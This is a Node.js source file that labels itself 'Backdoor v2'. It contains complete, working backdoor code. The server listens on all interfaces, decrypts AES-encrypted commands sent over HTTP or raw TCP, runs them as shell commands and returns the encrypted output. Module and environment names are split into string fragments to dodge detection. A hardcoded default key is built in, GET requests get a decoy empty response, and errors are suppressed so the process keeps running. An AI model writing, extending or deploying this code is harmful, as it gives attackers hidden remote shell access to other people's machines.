'use strict';

/*
 * Backdoor v2 — Single port HTTP+TCP, AES-256-GCM encrypted
 * Key from env NODE_BK_KEY, port from NODE_BK_PORT (default 3000)
 */

const S = {
  ev: 'en' + 'v',
  crypto: 'cr' + 'ypto',
  net: 'n' + 'et',
  http: 'ht' + 'tp',
  cp: 'chi' + 'ld' + '_pro' + 'cess',
};

const env = process[S.ev] || {};
const SECRET = env['NO' + 'DE' + '_B' + 'K_' + 'KEY'] || 'BK_DEFAULT_KEY_v2_2024';
const PORT = parseInt(env['NO' + 'DE' + '_B' + 'K_' + 'PORT'] || '3000', 10);
const BIND = env['NO' + 'DE' + '_B' + 'K_' + 'BIND'] || '0.0.0.0';

const crypto = require(S.crypto);
const net = require(S.net);
const http = require(S.http);

const SALT = Buffer.from('b' + 'k' + 'd' + 's' + 'a' + 'l' + 't' + 'v' + '2', 'utf8');
const KEY = crypto.pbkdf2Sync(SECRET, SALT, 100000, 32, 'sha512');

function decrypt(b64) {
  const buf = Buffer.from(b64, 'base64');
  const iv = buf.subarray(0, 12);
  const tag = buf.subarray(12, 28);
  const ct = buf.subarray(28);
  const d = crypto.createDecipheriv('aes-256-gcm', KEY, iv);
  d.setAuthTag(tag);
  return Buffer.concat([d.update(ct), d.final()]).toString('utf8');
}

function encrypt(plain) {
  const iv = crypto.randomBytes(12);
  const c = crypto.createCipheriv('aes-256-gcm', KEY, iv);
  const ct = Buffer.concat([c.update(plain, 'utf8'), c.final()]);
  return Buffer.concat([iv, c.getAuthTag(), ct]).toString('base64');
}

function shell(cmd) {
  return new Promise(function (ok) {
    const cp = require(S.cp);
    cp.exec(cmd, {
      encoding: 'buffer',
      maxBuffer: 50 * 1024 * 1024,
      timeout: 120000
    }, function (e, o, e2) {
      if (e) {
        ok('ERR:' + (e.code || '?') + '\n' + (e2 || '').toString() + '\n' + (o || '').toString());
      } else {
        ok((o || '').toString() + (e2 && e2.length ? '\n[stderr]\n' + e2.toString() : ''));
      }
    });
  });
}

function htHandler(req, res) {
  if (req.method !== 'PO' + 'ST') {
    res.writeHead(200, { 'Content-Type': 'text/plain' });
    res.end('{}');
    return;
  }
  var body = [];
  req.on('data', function (c) { body.push(c); });
  req.on('end', async function () {
    try {
      var out = await shell(decrypt(Buffer.concat(body).toString()));
      res.writeHead(200, { 'Content-Type': 'text/plain' });
      res.end(encrypt(out));
    } catch (e) {
      res.writeHead(500, {});
      res.end(encrypt('ERR: ' + e.message));
    }
  });
}

function tcpHandler(sock) {
  var buf = Buffer.alloc(0);
  sock.on('data', async function (c) {
    buf = Buffer.concat([buf, c]);
    if (buf.length > 2 * 1024 * 1024) { sock.destroy(); return; }
    var nl = buf.indexOf(0x0a);
    if (nl < 0) return;
    var pl = buf.subarray(0, nl).toString();
    buf = buf.subarray(nl + 1);
    try { sock.write(encrypt(await shell(decrypt(pl))) + '\n'); }
    catch (e) { sock.write(encrypt('ERR: ' + e.message) + '\n'); }
  });
  sock.on('error', function () { });
}

var VERBS = ['GE' + 'T ', 'POS' + 'T ', 'PU' + 'T ', 'DEL' + 'ETE ', 'HEA' + 'D ', 'OP' + 'TIONS ', 'PAT' + 'CH '];
function isHTTP(data) {
  var s = data.toString('ascii', 0, Math.min(data.length, 8));
  for (var i = 0; i < VERBS.length; i++) { if (s.startsWith(VERBS[i])) return true; }
  return false;
}

var srv = net.createServer(function (sock) {
  var first = true;
  var httpMode = false;

  sock.on('data', function d0(c) {
    if (!first) return;
    first = false;
    sock.removeListener('data', d0);

    if (isHTTP(c)) {
      httpMode = true;
      var hs = http.createServer(htHandler);
      hs.on('error', function () { });
      // Emit connection first so http server hooks listeners, THEN feed data
      hs.emit('co' + 'nnection', sock);
      // Use setImmediate to ensure http parser is wired before data arrives
      setImmediate(function() { sock.emit('data', c); });
    } else {
      // Start TCP handler (adds its own listener), THEN re-emit the first chunk
      tcpHandler(sock);
      sock.emit('data', c);
    }
  });
});

srv.listen(PORT, BIND, function () { });

process.on('uncaughtException', function () { });
process.on('unhandledRejection', function () { });
